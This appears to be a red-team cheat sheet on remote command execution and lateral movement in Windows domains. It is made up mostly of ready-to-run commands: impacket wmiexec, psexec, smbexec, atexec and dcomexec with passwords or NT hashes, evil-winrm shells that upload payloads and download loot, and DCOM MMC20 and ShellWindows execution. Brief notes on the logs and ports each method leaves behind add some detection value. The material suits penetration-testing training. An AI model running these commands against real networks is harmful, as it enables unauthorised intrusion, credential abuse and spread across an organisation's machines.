# Remote Execution Methods

Multiple protocols allow remote command execution once you have valid
credentials. Each leaves a different forensic footprint.

### WMI Execution

```bash
# impacket wmiexec -- semi-interactive shell via WMI
impacket-wmiexec corp.local/admin:Password1@10.10.10.50

# Execute a single command
impacket-wmiexec corp.local/admin:Password1@10.10.10.50 "ipconfig /all"

# With hash
impacket-wmiexec -hashes :<NT_HASH> corp.local/admin@10.10.10.50
```

WMI does not create a service. Output is written to a temporary file on the
ADMIN$ share and read back. Generates WMI event logs (Microsoft-Windows-WMI-Activity).

### WinRM / PSRemoting

```bash
# evil-winrm interactive shell
evil-winrm -i 10.10.10.50 -u admin -p 'Password1'

# With hash
evil-winrm -i 10.10.10.50 -u admin -H <NT_HASH>

# Upload/download files
upload /local/path/payload.exe C:\Windows\Temp\payload.exe
download C:\Users\admin\Desktop\flag.txt /local/loot/flag.txt
```

```powershell
# Native PowerShell remoting
$cred = Get-Credential
Enter-PSSession -ComputerName 10.10.10.50 -Credential $cred
Invoke-Command -ComputerName 10.10.10.50 -Credential $cred -ScriptBlock { whoami }
```

WinRM requires port 5985 (HTTP) or 5986 (HTTPS) open and the user in the
Remote Management Users group (or local admin).

### PsExec and Alternatives

```bash
# impacket psexec -- creates a service, uploads binary
impacket-psexec corp.local/admin:Password1@10.10.10.50

# smbexec -- no binary upload, uses cmd.exe service
impacket-smbexec corp.local/admin:Password1@10.10.10.50

# atexec -- scheduled task execution
impacket-atexec corp.local/admin:Password1@10.10.10.50 "whoami"

# dcomexec -- DCOM MMC20.Application or ShellWindows
impacket-dcomexec -object MMC20 corp.local/admin:Password1@10.10.10.50
```

### DCOM Lateral Movement

```powershell
# Instantiate MMC20.Application on remote host
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","10.10.10.50"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c whoami > C:\dcom_proof.txt","7")

# ShellWindows method
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","10.10.10.50"))
$com.item().Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\Windows\System32",$null,0)
```

DCOM requires port 135 plus dynamic RPC ports. Generates DCOM event logs
(DistributedCOM 10016 errors are common indicators).

---
